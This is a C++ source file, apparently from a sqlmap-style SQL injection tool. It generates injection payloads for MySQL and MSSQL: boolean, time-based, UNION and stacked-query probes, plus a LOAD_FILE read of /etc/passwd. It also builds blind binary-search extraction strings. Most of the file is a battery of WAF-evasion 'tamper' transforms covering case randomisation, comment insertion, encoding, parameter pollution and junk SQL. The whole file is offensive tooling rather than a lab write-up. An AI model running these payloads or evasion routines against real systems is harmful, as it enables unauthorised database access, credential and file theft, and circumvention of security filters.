#include "InjectCore.h"
#include "Utils.h"
#include "CryptoUtil.h"
#include <algorithm>
#include <random>
#include <ctime>
#include <cctype>

std::vector<std::string> InjectCore::GenFullPayloads(const SqlmapConfig& cfg, DBType dbType, const std::string& closeChar)
{
    std::vector<std::string> payloads;
    std::string c = closeChar;

    payloads.push_back(c);
    payloads.push_back(c + " OR 1=1-- -");
    payloads.push_back(c + " OR 2>1#");
    payloads.push_back(c + " AND 1=2-- -");
    payloads.push_back(c + " OR ASCII(SUBSTRING(VERSION(),1,1))>50-- -");

    if (dbType == DB_MYSQL)
    {
        payloads.push_back(c + " AND SLEEP(" + std::to_string(cfg.timeDelaySecond) + ")-- -");
        payloads.push_back(c + " AND BENCHMARK(1000000,MD5(RAND()))-- -");
        payloads.push_back(c + " AND (SELECT COUNT(*) FROM INFORMATION_SCHEMA.COLUMNS A,INFORMATION_SCHEMA.TABLES B)>0-- -");
        payloads.push_back(c + " AND IF(1>2,0,SLEEP(" + std::to_string(cfg.timeDelaySecond) + "))-- -");
        payloads.push_back(c + " AND UPDATEXML(1,VERSION(),1)-- -");
        payloads.push_back(c + " UNION SELECT 1,VERSION(),3-- -");
        payloads.push_back(c + " UNION SELECT NULL,DATABASE(),NULL-- -");
        payloads.push_back(c + ";SELECT VERSION();-- -");
    }
    else if (dbType == DB_MSSQL)
    {
        payloads.push_back(c + " WAITFOR DELAY '00:00:" + std::to_string(cfg.timeDelaySecond) + "'--");
        payloads.push_back(c + " AND GETDATE()+'00:00:" + std::to_string(cfg.timeDelaySecond) + "' > GETDATE()--");
        payloads.push_back(c + " UNION SELECT @@VERSION,NULL--");
    }

    payloads.push_back(c + " oR 1>2-- -");
    payloads.push_back(c + " EXISTS(SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES)-- -");

    if (cfg.testLevel >= 3)
    {
        payloads.push_back(c + " AND BENCHMARK(1000000,MD5(1))-- -");
        payloads.push_back(c + " OR (SELECT COUNT(*) FROM users)>0-- -");
    }
    if (cfg.testRisk >= 2)
    {
        payloads.push_back(c + " AND (SELECT LOAD_FILE('/etc/passwd')) IS NULL-- -");
    }
    return payloads;
}

std::string InjectCore::GenBinaryBoolPayload(const std::string& sql, int pos, unsigned char midVal, bool isGreater, DBType dbType, const std::string& closeChar)
{
    std::string pay;
    if (isGreater)
        pay = closeChar + " AND ASCII(SUBSTRING((" + sql + ")," + std::to_string(pos) + ",1))>" + std::to_string(midVal) + "-- -";
    else
        pay = closeChar + " AND ASCII(SUBSTRING((" + sql + ")," + std::to_string(pos) + ",1))<=" + std::to_string(midVal) + "-- -";
    return pay;
}

std::string InjectCore::WrapPayload(const std::string& payload, const SqlmapConfig& cfg, const std::string& closeChar)
{
    return cfg.payloadPrefix + payload + cfg.payloadSuffix;
}

TamperType InjectCore::StrToTamperType(const std::string& tamperName)
{
    if (tamperName == "space2comment") return TAMPER_SPACE2COMMENT;
    if (tamperName == "space2hash") return TAMPER_SPACE2HASH;
    if (tamperName == "space2tab") return TAMPER_SPACE2TAB;
    if (tamperName == "space2newline") return TAMPER_SPACE2NEWLINE;
    if (tamperName == "space2plus") return TAMPER_SPACE2PLUS;
    if (tamperName == "lowercase") return TAMPER_LOWERCASE;
    if (tamperName == "uppercase") return TAMPER_UPPERCASE;
    if (tamperName == "randomcase") return TAMPER_RANDOMCASE;
    if (tamperName == "urlencode") return TAMPER_URLENCODE;
    if (tamperName == "doubleurlencode") return TAMPER_DOUBLEURLENCODE;
    if (tamperName == "hexencode") return TAMPER_HEXENCODE;
    if (tamperName == "base64encode") return TAMPER_BASE64ENCODE;
    if (tamperName == "inlinecomment") return TAMPER_INLINECOMMENT;
    if (tamperName == "multicomment") return TAMPER_MULTICOMMENT;
    if (tamperName == "keywordsplit") return TAMPER_KEYWORDSPLIT;
    if (tamperName == "randompadding") return TAMPER_RANDOMPADDING;
    if (tamperName == "apostrophemask") return TAMPER_APOSTROPHEMASK;
    if (tamperName == "nullencodequote") return TAMPER_NULLENCODEQUOTE;
    if (tamperName == "betweenand") return TAMPER_BETWEENAND;
    if (tamperName == "greaterreplace") return TAMPER_GREATERREPLACE;
    if (tamperName == "newlinebreak") return TAMPER_NEWLINEBREAK;
    if (tamperName == "mysqlsplit") return TAMPER_MYSQLSPLIT;
    if (tamperName == "hpp") return TAMPER_HPP;
    if (tamperName == "ordinal") return TAMPER_ORDINAL;
    if (tamperName == "spaceobfuscate") return TAMPER_SPACEOBFUSCATE;
    if (tamperName == "junksqlfill") return TAMPER_JUNK_SQL_FILL;
    if (tamperName == "timedeform") return TAMPER_TIME_DEFORM;
    return TAMPER_SPACE2COMMENT;
}

std::string InjectCore::TamperSpace2Comment(std::string pay)
{
    std::replace(pay.begin(), pay.end(), ' ', '*');
    return pay;
}

std::string InjectCore::TamperSpace2Hash(std::string pay)
{
    std::replace(pay.begin(), pay.end(), ' ', '#');
    return pay;
}

std::string InjectCore::TamperSpace2Tab(std::string pay)
{
    std::replace(pay.begin(), pay.end(), ' ', '\t');
    return pay;
}

std::string InjectCore::TamperSpace2Newline(std::string pay)
{
    std::replace(pay.begin(), pay.end(), ' ', '\n');
    return pay;
}

std::string InjectCore::TamperSpace2Plus(std::string pay)
{
    std::replace(pay.begin(), pay.end(), ' ', '+');
    return pay;
}

std::string InjectCore::TamperLowerCase(std::string pay)
{
    std::transform(pay.begin(), pay.end(), pay.begin(), ::tolower);
    return pay;
}

std::string InjectCore::TamperUpperCase(std::string pay)
{
    std::transform(pay.begin(), pay.end(), pay.begin(), ::toupper);
    return pay;
}

std::string InjectCore::TamperRandomCase(std::string pay)
{
    std::mt19937 rng((unsigned int)time(nullptr));
    std::uniform_int_distribution<> rd(0, 1);
    for (char& c : pay)
    {
        if (isalpha(c))
            c = rd(rng) ? toupper(c) : tolower(c);
    }
    return pay;
}

std::string InjectCore::TamperUrlEncode(std::string pay)
{
    return Utils::UrlEncode(pay);
}

std::string InjectCore::TamperDoubleUrlEncode(std::string pay)
{
    return Utils::UrlEncode(Utils::UrlEncode(pay));
}

std::string InjectCore::TamperHexEncode(std::string pay)
{
    return CryptoUtil::HexEncode(pay);
}

std::string InjectCore::TamperBase64Encode(std::string pay)
{
    return CryptoUtil::Base64Encode(pay);
}

std::string InjectCore::TamperInlineComment(std::string pay)
{
    std::string res;
    for (size_t i = 0;i < pay.size();i++)
    {
        res += pay[i];
        if (isalpha(pay[i]) && i % 2 == 1)
            res += "/**/";
    }
    return res;
}

std::string InjectCore::TamperMultiComment(std::string pay)
{
    size_t pos = pay.find(" ");
    if (pos != std::string::npos)
        pay.insert(pos, "/*abc123xyz*/");
    return pay;
}

std::string InjectCore::TamperKeywordSplit(std::string pay)
{
    size_t orPos = pay.find("OR");
    if (orPos != std::string::npos) pay.insert(orPos + 1, "/**/");
    size_t andPos = pay.find("AND");
    if (andPos != std::string::npos) pay.insert(andPos + 1, "/**/");
    return pay;
}

std::string InjectCore::TamperRandomPadding(std::string pay)
{
    std::mt19937 rng((unsigned int)time(nullptr));
    std::uniform_int_distribution<> rdLen(2, 5);
    std::string front(rdLen(rng), 'x');
    std::string back(rdLen(rng), 'z');
    return front + pay + back;
}

std::string InjectCore::TamperApostropheMask(std::string pay)
{
    size_t pos;
    while ((pos = pay.find("'")) != std::string::npos)
        pay.replace(pos, 1, "%27");
    return pay;
}

std::string InjectCore::TamperNullEncodeQuote(std::string pay)
{
    size_t pos;
    while ((pos = pay.find("'")) != std::string::npos)
        pay.replace(pos, 1, "%00'%00");
    return pay;
}

std::string InjectCore::TamperBetweenAnd(std::string pay)
{
    size_t pos;
    while ((pos = pay.find(">")) != std::string::npos)
        pay.replace(pos, 1, "BETWEEN 1 AND");
    return pay;
}

std::string InjectCore::TamperGreaterReplace(std::string pay)
{
    size_t pos;
    while ((pos = pay.find(">")) != std::string::npos)
        pay.replace(pos, 1, "<@");
    return pay;
}

std::string InjectCore::TamperNewlineBreak(std::string pay)
{
    size_t pos = pay.find("AND");
    if (pos != std::string::npos) pay.insert(pos, "\n");
    return pay;
}

std::string InjectCore::TamperMysqlSplit(std::string pay)
{
    size_t verPos = pay.find("VERSION()");
    if (verPos != std::string::npos)
        pay.replace(verPos, 9, "VERSIO\nN()");
    return pay;
}

std::string InjectCore::TamperHppObfuscate(std::string pay)
{
    return pay + "&dummy=' OR 1=1";
}

std::string InjectCore::TamperOrdinalObfuscate(std::string pay)
{
    size_t pos;
    while ((pos = pay.find("'1'")) != std::string::npos)
        pay.replace(pos, 3, "CHAR(49)");
    return pay;
}

std::string InjectCore::TamperSpaceObfuscate(std::string pay)
{
    std::mt19937 rng((unsigned int)time(nullptr));
    std::uniform_int_distribution<> rd(0, 2);
    for (size_t i = 0;i < pay.size();i++)
    {
        if (pay[i] == ' ')
        {
            int t = rd(rng);
            if (t == 0) pay[i] = '\t';
            if (t == 1) pay[i] = '\n';
        }
    }
    return pay;
}

std::string InjectCore::TamperJunkSqlFill(std::string pay)
{
    std::vector<std::string> junkSqlList = {
        " AND (SELECT 1)=1 ",
        " AND NULL IS NOT NULL ",
        " OR (SELECT 'a')='a' ",
        " AND ASCII('x')>0 "
    };
    std::mt19937 rng((unsigned int)time(nullptr));
    std::uniform_int_distribution<> randIdx(0, (int)junkSqlList.size() - 1);
    size_t andPos = pay.find("AND");
    size_t orPos = pay.find("OR");
    if (andPos != std::string::npos)
        pay.insert(andPos + 3, junkSqlList[randIdx(rng)]);
    else if (orPos != std::string::npos)
        pay.insert(orPos + 2, junkSqlList[randIdx(rng)]);
    return pay;
}

std::string InjectCore::TamperTimeDeform(std::string pay)
{
    size_t sleepPos = pay.find("SLEEP(");
    if (sleepPos != std::string::npos)
    {
        pay.replace(sleepPos, 6, "BENCHMARK(800000,MD5");
        size_t endPos = pay.find(")", sleepPos);
        if (endPos != std::string::npos) pay.insert(endPos, ")");
    }
    size_t ifPos = pay.find("IF(");
    if (ifPos != std::string::npos) pay.insert(ifPos + 3, "(1>0),");
    return pay;
}

std::string InjectCore::TamperEncodePayload(std::string payload, const SqlmapConfig& cfg)
{
    for (std::string tamName : cfg.tamperList)
    {
        TamperType type = StrToTamperType(tamName);
        switch (type)
        {
        case TAMPER_SPACE2COMMENT: payload = TamperSpace2Comment(payload); break;
        case TAMPER_SPACE2HASH: payload = TamperSpace2Hash(payload); break;
        case TAMPER_SPACE2TAB: payload = TamperSpace2Tab(payload); break;
        case TAMPER_SPACE2NEWLINE: payload = TamperSpace2Newline(payload); break;
        case TAMPER_SPACE2PLUS: payload = TamperSpace2Plus(payload); break;
        case TAMPER_LOWERCASE: payload = TamperLowerCase(payload); break;
        case TAMPER_UPPERCASE: payload = TamperUpperCase(payload); break;
        case TAMPER_RANDOMCASE: payload = TamperRandomCase(payload); break;
        case TAMPER_URLENCODE: payload = TamperUrlEncode(payload); break;
        case TAMPER_DOUBLEURLENCODE: payload = TamperDoubleUrlEncode(payload); break;
        case TAMPER_HEXENCODE: payload = TamperHexEncode(payload); break;
        case TAMPER_BASE64ENCODE: payload = TamperBase64Encode(payload); break;
        case TAMPER_INLINECOMMENT: payload = TamperInlineComment(payload); break;
        case TAMPER_MULTICOMMENT: payload = TamperMultiComment(payload); break;
        case TAMPER_KEYWORDSPLIT: payload = TamperKeywordSplit(payload); break;
        case TAMPER_RANDOMPADDING: payload = TamperRandomPadding(payload); break;
        case TAMPER_APOSTROPHEMASK: payload = TamperApostropheMask(payload); break;
        case TAMPER_NULLENCODEQUOTE: payload = TamperNullEncodeQuote(payload); break;
        case TAMPER_BETWEENAND: payload = TamperBetweenAnd(payload); break;
        case TAMPER_GREATERREPLACE: payload = TamperGreaterReplace(payload); break;
        case TAMPER_NEWLINEBREAK: payload = TamperNewlineBreak(payload); break;
        case TAMPER_MYSQLSPLIT: payload = TamperMysqlSplit(payload); break;
        case TAMPER_HPP: payload = TamperHppObfuscate(payload); break;
        case TAMPER_ORDINAL: payload = TamperOrdinalObfuscate(payload); break;
        case TAMPER_SPACEOBFUSCATE: payload = TamperSpaceObfuscate(payload); break;
        case TAMPER_JUNK_SQL_FILL: payload = TamperJunkSqlFill(payload); break;
        case TAMPER_TIME_DEFORM: payload = TamperTimeDeform(payload); break;
        default:break;
        }
    }
    if (!cfg.skipUrlEncode) payload = Utils::UrlEncode(payload);
    return payload;
}